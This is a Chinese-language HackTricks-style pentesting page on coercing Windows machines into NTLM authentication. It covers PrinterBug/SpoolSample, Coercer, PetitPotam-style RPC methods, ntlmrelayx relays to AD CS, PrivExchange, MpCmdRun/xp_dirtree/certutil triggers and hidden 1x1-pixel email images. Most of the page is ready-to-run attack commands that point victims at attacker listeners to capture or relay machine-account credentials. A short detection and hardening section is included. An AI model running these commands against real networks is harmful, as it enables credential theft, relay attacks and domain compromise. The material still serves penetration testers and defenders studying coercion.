# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>强制 NTLM 特权身份验证

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers) 是一个用 C# 编写的**集合**，使用 MIDL 编译器实现**远程身份验证触发**，以避免依赖第三方组件。

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>滥用后台打印程序服务

如果 _**Print Spooler**_ 服务**已启用，** 你可以使用一些已知的 AD 凭据，向域控制器的打印服务器**请求**有关新打印作业的**更新**，然后 让它**将通知发送到某个系统**。\
请注意，当打印机向任意系统发送通知时，它需要向该**系统** **进行身份验证**。因此，攻击者可以让 _**Print Spooler**_ 服务向任意系统进行身份验证，而该服务会在此身份验证过程中**使用计算机帐户**。

在底层，经典的 **PrinterBug** 原语通过 **`\\PIPE\\spoolss`** 滥用 **`RpcRemoteFindFirstPrinterChangeNotificationEx`**。攻击者首先打开一个打印机/服务器句柄，然后在 `pszLocalMachine` 中提供一个伪造的客户端名称，使目标后台打印程序创建一个**返回攻击者控制主机**的通知通道。这就是为什么其效果是**强制出站身份验证**，而不是直接执行代码。<sup>[[2]](#references)</sup>\
如果你要寻找后台打印程序本身的 **RCE/LPE**，请查看 [PrintNightmare](printnightmare.md)。本页重点介绍**强制身份验证与中继**。

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>查找域中的 Windows 服务器

使用 PowerShell 列出 Windows 主机。服务器通常是优先级最高的目标，因此应先重点关注它们：

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>查找正在侦听的后台打印程序服务

使用经过轻微修改的 @mysmartlogin（Vincent Le Toux）的 [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket)，查看后台打印程序服务是否正在侦听：

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

你也可以在 Linux 上使用 `rpcdump.py`，并查找 **MS-RPRN** 协议：

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

或者在 Linux 上使用 **NetExec/CrackMapExec** 快速测试主机：

```bash
nxc smb targets.txt -u user -p password -M spooler
```

如果你想**枚举强制身份验证攻击面**，而不只是检查后台打印程序端点是否存在，可以使用 **Coercer 扫描模式**：<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

这很有用，因为在 EPM 中看到端点，只能说明打印 RPC 接口已注册。它**并不**能保证在你当前的权限下可以访问所有强制身份验证方法，也不能保证主机会产生可用的身份验证流程。

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>要求服务向任意主机进行身份验证

你可以从[原始代码库](https://github.com/leechristensen/SpoolSample)编译 SpoolSample。

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

如果你使用 Linux，也可以使用 [**3xocyte 的 dementor.py**](https://github.com/NotMedic/NetNTLMtoSilverTicket) 或 [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py)

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

使用 **Coercer**，你可以直接针对后台打印程序接口，避免猜测开放了哪个 RPC 方法：<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>现代 RPC-over-TCP 回调

不要假设成功调用 `RpcRemoteFindFirstPrinterChangeNotificationEx` 就一定会在 TCP/445 上产生流量。**Windows 11 22H2 及更高版本默认使用基于 TCP 的 RPC 进行打印通信**；除非通过策略或 `RpcUseNamedPipeProtocol=1` 恢复，否则基于命名管道的 RPC 已禁用。因此，仅支持旧版 SMB 的监听器可能会报告触发请求已发送，却始终收不到回调。Microsoft 文档指出，常规打印 RPC 使用 TCP/135（端点映射器）以及动态 RPC 端口；组织可以限制此端口范围，或指定固定的打印 RPC 端口。<sup>[[10]](#references)</sup>

当前版本的 **Impacket `ntlmrelayx.py`** 包含 RPC 中继服务器和一个小型端点映射器，默认在 TCP/135 上启用。此支持于 2025 年 6 月合并，专门针对已演示的 PrinterBug-to-AD-CS 攻击链，使得即使受害者没有回退到 SMB/WebDAV，也能中继经过身份验证的 RPC 回调。<sup>[[11]](#references)</sup>

Impacket 0.13.0 及更高版本包含 RPC 中继/EPM 支持。**Impacket 0.13.0 及更高版本**。在排查 TCP/135 监听器未启动的问题之前，请确认执行的不是旧版打包的 `ntlmrelayx.py`；帮助输出中应能看到这两个 RPC 服务器开关。<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

在中继输出中查找 `Setting up RPC Server on port 135` 和 `RPCD: Received connection`。如果 RPC 调用返回预期错误，但监听器没有收到任何连接，请检查受害者的打印 RPC 传输策略、出站过滤、DNS 解析，以及是否已有其他进程占用 TCP/135。还要确保启动 `ntlmrelayx` 时没有使用 `--no-rpc-server`。

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>使用 WebClient 强制通过 HTTP 而非 SMB

对于仍使用**基于命名管道的 RPC**的系统（旧版系统或通过策略恢复此行为的系统），经典 PrinterBug 通常会向 `\\attacker\share` 发起 **SMB** 身份验证，这仍可用于**捕获**、**中继到 HTTP 目标**或**中继到未启用 SMB 签名的目标**。\
不过，**SMB 到 SMB**的中继经常会被**SMB 签名**阻止，因此操作人员可能更倾向于强制使用 **HTTP/WebDAV** 身份验证。这并非上述基于 TCP 的 RPC 行为的回退方式。

如果目标上的 **WebClient** 服务正在运行，可以按如下形式指定监听器，以便 Windows 使用**基于 HTTP 的 WebDAV**：

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

将其与 **`ntlmrelayx --adcs`** 或其他 HTTP 中继目标结合使用尤其有用，因为这样就不必依赖被强制连接上的 SMB 可中继性。需要特别注意的是，受害者上的 **WebClient 必须正在运行**，HTTP/WebDAV 变体才能生效。

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>与非约束委派结合使用

如果攻击者已攻陷一台配置了[非约束委派](unconstrained-delegation.md)的计算机，就可以**强制打印机向该计算机进行身份验证**。随后，打印机计算机帐户的 **TGT** 会缓存在非约束委派主机的内存中，攻击者可以将其取出，并通过[传递票证](pass-the-ticket.md)加以重用。

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>检测与加固注意事项

对于不需要打印的 DC、PAW 或服务器，移除 PrinterBug 最可靠的方法是停止并禁用 Spooler。如果必须使用打印功能，应加固所有可能的中继目标（SMB 服务器签名、LDAP 签名/通道绑定，以及 AD CS 等 HTTP 服务上的 EPA），而不要认为只要阻止回调路径上的 TCP/445 就足够了。<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

如果主机仍需要**本地打印**，可以使用范围更窄的控制措施：GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`。此设置会阻止后台打印程序接受远程客户端连接（以及打印机共享），同时保留本地服务功能；应用后重启后台打印程序，然后重复上文的 MS-RPRN 可达性检查。<sup>[[13]](#references)</sup>

检测时应关联经身份验证的 MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab` 调用（尤其是带有非本地回调值的 opnum 62/65），以及后台打印程序主机随即发起的出站 SMB、HTTP 或 RPC 连接。建立**接口 UUID/opnum 和源/目标配对**的基线，而不只是监控对 `\PIPE\spoolss` 的访问，因为当前的打印堆栈可能通过 RPC-over-TCP 发起回调。<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>强制进行 RPC 身份验证

[强制器](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC UNC 路径强制触发矩阵（会触发出站身份验证的接口/opnum）
- MS-RPRN（打印系统远程协议）
  - 管道：\\PIPE\\spoolss
  - 接口 UUID：12345678-1234-abcd-ef00-0123456789ab
  - Opnum：62 RpcRemoteFindFirstPrinterChangeNotification；65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - 工具：PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR（打印系统异步远程协议）
  - 管道：\\PIPE\\spoolss
  - 接口 UUID：76f03f96-cdfd-44fc-a22c-64950a001209
  - 备注：同一后台打印程序管道上的异步打印接口；使用 Coercer 枚举指定主机上可访问的方法<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR（加密文件系统远程协议）
  - 管道：\\PIPE\\efsrpc（也可通过 \\PIPE\\lsarpc、\\PIPE\\samr、\\PIPE\\lsass、\\PIPE\\netlogon）
  - 接口 UUID：c681d488-d850-11d0-8c52-00c04fd90f7e；df1941c5-fe89-4e79-bf10-463657acf44d
  - 常被滥用的 Opnum：0、4、5、6、7、12、13、15、16
  - 工具：PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM（DFS 命名空间管理）
  - 管道：\\PIPE\\netdfs
  - 接口 UUID：4fc742e0-4a10-11cf-8273-00aa004ae673
  - 操作号：12 NetrDfsAddStdRoot；13 NetrDfsRemoveStdRoot
  - 工具：DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP（文件服务器远程 VSS）
  - 管道：\\PIPE\\FssagentRpc
  - 接口 UUID：a8e0653c-2744-4389-a61d-7373df8b2292
  - 操作号：8 IsPathSupported；9 IsPathShadowCopied
  - 工具：ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN（事件日志远程处理）
  - 管道：\\PIPE\\even
  - 接口 UUID：82273fdc-e32a-18c3-3f78-827929dc23ea
  - 操作号：9 ElfrOpenBELW
  - 工具：CheeseOunce<sup>[[1]](#references)</sup>

注意：这些方法接受可携带 UNC 路径的参数（例如 `\\attacker\share`）。处理该路径时，Windows 会以计算机/用户上下文向该 UNC 进行身份验证，从而可捕获或中继 NetNTLM。\
对于打印后台处理程序滥用，**MS-RPRN 操作号 65**仍是最常见且文档最完善的原语，因为协议规范明确指出，服务器会向 `pszLocalMachine` 指定的客户端创建通知通道。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN：ElfrOpenBELW（操作号 9）强制身份验证
- 接口：通过 \\PIPE\\even 使用 MS-EVEN（接口 UUID 82273fdc-e32a-18c3-3f78-827929dc23ea）<sup>[[3]](#references)</sup>
- 调用签名：ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- 效果：目标会尝试打开提供的备份日志路径，并向攻击者控制的 UNC 进行身份验证。<sup>[[1]](#references)</sup>
- 实际用途：强制 Tier 0 资产（DC/RODC/Citrix 等）发出 NetNTLM，然后将其转发到 AD CS 端点（ESC8/ESC11 场景）或其他特权服务。<sup>[[1]](#references)</sup>

## PrivExchange

`PrivExchange`攻击源于**Exchange Server 的 `PushSubscription` 功能**中的一个缺陷。该功能允许任何拥有邮箱的域用户强制 Exchange 服务器通过 HTTP 向任意由客户端提供的主机进行身份验证。

默认情况下，**Exchange 服务以 SYSTEM 身份运行**，并被授予过多权限（具体来说，在 2019 年累积更新之前，它拥有**域上的 WriteDacl 权限**）。此缺陷可被利用来实现**将信息中继到 LDAP，进而提取域 NTDS 数据库**。在无法中继到 LDAP 的情况下，仍可利用此漏洞中继并向域内其他主机进行身份验证。成功利用此攻击后，只需使用任何经过身份验证的域用户帐户，即可立即获得域管理员权限。

## <span class="translation-source-anchor" id="inside-windows"></span>在 Windows 系统中

如果你已进入 Windows 机器，可以使用以下命令，强制 Windows 使用特权帐户连接到服务器：

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

或者使用另一种技术：[https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

可以使用 certutil.exe 这一 LOLBin（由 Microsoft 签名的二进制文件）来强制进行 NTLM 身份验证：

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTML 注入

### <span class="translation-source-anchor" id="via-email"></span>通过电子邮件

如果你知道要攻陷的机器上的用户的**电子邮件地址**，只需向他发送一封附带**1x1 像素图片**的电子邮件，例如：

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

受害者打开邮件后，Windows 就会尝试进行身份验证。

### <span class="translation-source-anchor" id="mitm"></span>中间人攻击

如果你能够实施中间人攻击，并向受害者浏览的页面注入 HTML，可以尝试注入如下图片：

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>强制 NTLM 身份验证和进行钓鱼的其他方法


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>破解 NTLMv1

如果你能够捕获[NTLMv1 挑战，请在此处了解如何破解](../ntlm/index.html#ntlmv1-attack)。\
_请记住，要破解 NTLMv1，你需要将 Responder 的挑战值设为 "1122334455667788"_



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Unit 42 – 身份验证强制技术不断演进](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN：RpcRemoteFindFirstPrinterChangeNotificationEx（操作码 65）](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN：EventLog 远程处理协议](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN：ElfrOpenBELW（操作码 9）](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – Windows 强制身份验证方法](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – Windows 11 中的打印 RPC 连接更新](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – 用于 ntlmrelayx 的 RPC 中继服务器和终结点映射器](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0 版本发布](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – 策略 CSP：允许打印后台处理程序接受客户端连接](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
